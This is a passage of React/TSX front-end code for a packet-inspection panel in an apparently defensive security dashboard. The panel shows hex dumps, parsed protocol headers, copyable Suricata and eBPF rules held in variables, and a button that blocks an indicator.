                    <span className="text-slate-500">Token:</span>
                    <code className="px-1.5 py-0.5 rounded bg-rose-950/70 border border-rose-800/80 text-rose-300">
                      {sig.matchedToken}
                    </code>
                  </div>
                </button>
              );
            })}
          </div>

          {activeSig && (
            <div className="bg-slate-950/70 border border-slate-800 rounded-xl px-3.5 py-2.5 text-xs text-slate-300 flex items-start gap-2">
              <Activity className="w-4 h-4 text-cyan-400 shrink-0 mt-0.5" />
              <p className="leading-relaxed">
                <strong className="text-slate-100 font-mono">{activeSig.sid}:</strong>{' '}
                {activeSig.explanation}
              </p>
            </div>
          )}
        </div>

        {/* Inspection Sub-View Tabs */}
        <div className="space-y-3">
          <div className="flex flex-wrap items-center gap-1.5 border-b border-slate-800 pb-2">
            {(
              [
                { id: 'payload', label: 'Hex & ASCII Wire Dissection', icon: Layers },
                { id: 'headers', label: 'Parsed L7 Protocol Fields', icon: FileCode2 },
                { id: 'rules', label: 'Suricata & eBPF Enforcement Rules', icon: Code2 },
              ] as const
            ).map((tab) => {
              const Icon = tab.icon;
              const active = activeTab === tab.id;
              return (
                <button
                  key={tab.id}
                  type="button"
                  onClick={() => setActiveTab(tab.id)}
                  className={`px-3 py-1.5 rounded-lg text-xs font-mono font-medium inline-flex items-center gap-1.5 whitespace-nowrap transition-colors cursor-pointer ${
                    active
                      ? 'bg-cyan-950/80 text-cyan-300 border border-cyan-700'
                      : 'text-slate-400 hover:text-slate-200 bg-slate-950 border border-slate-800'
                  }`}
                >
                  <Icon className="w-3.5 h-3.5" />
                  <span>{tab.label}</span>
                </button>
              );
            })}
          </div>

          {activeTab === 'payload' && (
            <div className="bg-slate-950 border border-slate-800 rounded-xl overflow-hidden">
              <div className="px-3.5 py-2 border-b border-slate-800 flex items-center justify-between text-[11px] font-mono text-slate-400">
                <span className="flex items-center gap-1.5">
                  <Radio className="w-3.5 h-3.5 text-cyan-400" />
                  Reassembled L7 Wire Frame (Matched signature bytes highlighted)
                </span>
                <span className="text-slate-500">ALPN: {profile.alpn}</span>
              </div>
              <div className="p-3.5 overflow-x-auto font-mono text-[11px] leading-5 space-y-0.5">
                {profile.hexRows.map((row) => (
                  <div key={row.offset} className="flex items-center gap-4 whitespace-pre">
                    <span className="text-slate-500 select-none w-10 shrink-0">{row.offset}</span>
                    <div className="flex items-center gap-1">
                      {row.hexBytes.map((byte, bIdx) => {
                        const isHighlighted =
                          row.highlightStart !== undefined &&
                          row.highlightEnd !== undefined &&
                          bIdx >= row.highlightStart &&
                          bIdx <= row.highlightEnd;
                        return (
                          <span
                            key={bIdx}
                            className={`w-5 text-center rounded ${
                              isHighlighted
                                ? 'bg-rose-500/25 text-rose-300 font-bold ring-1 ring-rose-500/50'
                                : 'text-slate-300'
                            } ${bIdx === 7 ? 'mr-1.5' : ''}`}
                          >
                            {byte}
                          </span>
                        );
                      })}
                    </div>
                    <span className="text-cyan-300/90 border-l border-slate-800 pl-3">
                      {row.ascii}
                    </span>
                  </div>
                ))}
              </div>
            </div>
          )}

          {activeTab === 'headers' && (
            <div className="bg-slate-950 border border-slate-800 rounded-xl overflow-hidden">
              <table className="w-full text-left text-xs font-mono">
                <thead className="bg-slate-900/90 border-b border-slate-800 text-slate-400">
                  <tr>
                    <th className="py-2.5 px-3.5">L7 Dissector Field</th>
                    <th className="py-2.5 px-3.5">Parsed Value</th>
                    <th className="py-2.5 px-3.5 text-right">Telemetry Note</th>
                  </tr>
                </thead>
                <tbody className="divide-y divide-slate-800/80">
                  {profile.parsedHeaders.map((hdr) => (
                    <tr key={hdr.field}>
                      <td className="py-2.5 px-3.5 text-slate-400 whitespace-nowrap">
                        {hdr.field}
                      </td>
                      <td className="py-2.5 px-3.5 text-slate-100 break-all">{hdr.value}</td>
                      <td className="py-2.5 px-3.5 text-right whitespace-nowrap">
                        {hdr.anomalyFlag ? (
                          <span className="px-2 py-0.5 rounded text-[10px] font-semibold bg-rose-950/70 text-rose-300 border border-rose-800/80">
                            {hdr.anomalyFlag}
                          </span>
                        ) : (
                          <span className="text-[10px] text-slate-500">Parsed</span>
                        )}
                      </td>
                    </tr>
                  ))}
                </tbody>
              </table>
            </div>
          )}

          {activeTab === 'rules' && (
            <div className="space-y-3">
              <div className="bg-slate-950 border border-slate-800 rounded-xl p-3.5 space-y-2">
                <div className="flex items-center justify-between">
                  <span className="text-[11px] font-mono font-bold text-cyan-300 uppercase">
                    Suricata 7.0 Inline IPS Rule
                  </span>
                  <button
                    type="button"
                    onClick={() => handleCopy(profile.suricataRule, 'suricata')}
                    className="px-2.5 py-1 rounded-md text-[11px] font-mono text-slate-200 bg-slate-900 hover:bg-slate-800 border border-slate-700 inline-flex items-center gap-1 cursor-pointer"
                  >
                    {copiedRule === 'suricata' ? (
                      <>
                        <Check className="w-3 h-3 text-emerald-400" />
                        <span>Copied</span>
                      </>
                    ) : (
                      <>
                        <Copy className="w-3 h-3" />
                        <span>Copy Rule</span>
                      </>
                    )}
                  </button>
                </div>
                <pre className="text-[11px] font-mono text-emerald-300 overflow-x-auto whitespace-pre-wrap break-all bg-slate-900/60 p-2.5 rounded-lg border border-slate-800">
                  {profile.suricataRule}
                </pre>
              </div>

              <div className="bg-slate-950 border border-slate-800 rounded-xl p-3.5 space-y-2">
                <div className="flex items-center justify-between">
                  <span className="text-[11px] font-mono font-bold text-amber-300 uppercase">
                    Kernel eBPF / Multi-OS Firewall Policy
                  </span>
                  <button
                    type="button"
                    onClick={() => handleCopy(profile.ebpfFilterSnippet, 'ebpf')}
                    className="px-2.5 py-1 rounded-md text-[11px] font-mono text-slate-200 bg-slate-900 hover:bg-slate-800 border border-slate-700 inline-flex items-center gap-1 cursor-pointer"
                  >
                    {copiedRule === 'ebpf' ? (
                      <>
                        <Check className="w-3 h-3 text-emerald-400" />
                        <span>Copied</span>
                      </>
                    ) : (
                      <>
                        <Copy className="w-3 h-3" />
                        <span>Copy Policy</span>
                      </>
                    )}
                  </button>
                </div>
                <pre className="text-[11px] font-mono text-cyan-300 overflow-x-auto whitespace-pre-wrap bg-slate-900/60 p-2.5 rounded-lg border border-slate-800">
                  {profile.ebpfFilterSnippet}
                </pre>
              </div>
            </div>
          )}
        </div>

        {/* Footer Actions */}
        <div className="flex flex-wrap items-center justify-between gap-3 pt-3 border-t border-slate-800">
          <div className="flex items-center gap-2 text-[11px] font-mono text-slate-400">
            <Lock className="w-3.5 h-3.5 text-emerald-400" />
            <span>Feed Source: {ioc.feedSource} · Confidence: {ioc.confidenceScore}%</span>
          </div>
          <div className="flex items-center gap-2">
            {onBlockIndicator && (
              <button
                type="button"
                disabled={isDenied}
                onClick={() => onBlockIndicator(ioc)}
                className={`px-3.5 py-2 text-xs font-mono font-bold rounded-lg inline-flex items-center gap-1.5 transition-colors cursor-pointer ${
                  isDenied
                    ? 'bg-emerald-950/70 text-emerald-300 border border-emerald-800 cursor-default'
                    : 'bg-rose-600 hover:bg-rose-500 text-white shadow-sm'
                }`}
              >
                <Shield className="w-3.5 h-3.5" />
                <span>
                  {isDenied ? 'Enforced in Global Deny List' : 'Enforce Global Deny & Block'}
                </span>
              </button>
            )}
            <button
              type="button"
              onClick={onClose}
              className="px-4 py-2 text-xs font-medium text-slate-200 bg-slate-800 hover:bg-slate-700 rounded-lg transition-colors cursor-pointer"
            >
              Close DPI Inspector
            </button>
          </div>
        </div>
      </div>
    </div>
  );
};
